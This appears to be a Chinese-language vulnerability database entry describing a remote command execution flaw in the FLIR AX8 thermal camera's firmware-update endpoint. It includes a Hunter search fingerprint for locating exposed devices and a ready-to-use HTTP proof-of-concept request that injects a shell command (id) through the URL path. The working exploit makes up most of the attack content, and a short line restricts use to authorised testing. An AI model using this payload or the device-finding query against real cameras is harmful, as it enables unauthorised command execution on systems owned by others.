---
title: FLIR-AX8热成像仪applyfirmware存在远程命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: FLIR AX8
published: '2024-10-08'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8282.html
biupoc_url: https://poc.biu.life/ti/4zYyVAeGtUkrqp0fZXGoxyMcpxk8rV5PKXFhImIhW9qX-MkFu68-FQ0bBytKxYNHoiHoANBn-m9U03JgzK8TQEYZj0VzSltqhkHVVLGPvDZLxj3G4Y0_Ptmd
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/FLIR/FLIR-AX8%E7%83%AD%E6%88%90%E5%83%8F%E4%BB%AAapplyfirmware%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8282.html
- https://wiki.shikangsi.com/list/wiki/?page=28
- https://cve.imfht.com/poc_detail/a66c54e2bdcf63e1926eed37701ad8155c704a0f
- https://github.com/YZS17/CVE-2024-48762
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://rules.evebox.org/pub/et/open/2065891
---

# FLIR-AX8热成像仪applyfirmware存在远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4zYyVAeGtUkrqp0fZXGoxyMcpxk8rV5PKXFhImIhW9qX-MkFu68-FQ0bBytKxYNHoiHoANBn-m9U03JgzK8TQEYZj0VzSltqhkHVVLGPvDZLxj3G4Y0_Ptmd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：FLIR AX8
- **收录日期**：2024-10-08
- **PoC 状态**：Public

## 描述

美国菲力尔公司（TeledyneFLIR）专注于设计、开发、生产、营销和推广用于增强态势感知力的专业技术。该公司的FLIR-AX8热成像仪applyfirmware存在远程命令执行漏洞，允许攻击者在目标服务器上执行任意系统命令，可能导致服务器被完全控制、数据泄露或破坏，严重威胁系统安全。

## PoC

```http
# FLIR-AX8热成像仪applyfirmware存在远程命令执行漏洞



FLIR-AX8热成像仪applyfirmware存在远程命令执行漏洞，允许攻击者在目标服务器上执行任意系统命令，可能导致服务器被完全控制、数据泄露或破坏，严重威胁系统安全。



## hunter



```javascript

web.icon=="f4370ff0b4763e18159cd7cdf36a4542"

```



## poc



```javascript

GET /settings/applyfirmware/;id>123457.txt;/false HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept-Encoding: gzip, deflate

Connection: close

Cookie: ******

Upgrade-Insecure-Requests: 1

Priority: u=0, i

```
```

独立文件：[`pocs/2024/2024_flir-ax8热成像仪applyfirmware存在远程命令执行漏洞.http`](../../pocs/2024/2024_flir-ax8热成像仪applyfirmware存在远程命令执行漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8282.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/FLIR/FLIR-AX8%E7%83%AD%E6%88%90%E5%83%8F%E4%BB%AAapplyfirmware%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8282.html
- https://wiki.shikangsi.com/list/wiki/?page=28
- https://cve.imfht.com/poc_detail/a66c54e2bdcf63e1926eed37701ad8155c704a0f
- https://github.com/YZS17/CVE-2024-48762
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://rules.evebox.org/pub/et/open/2065891
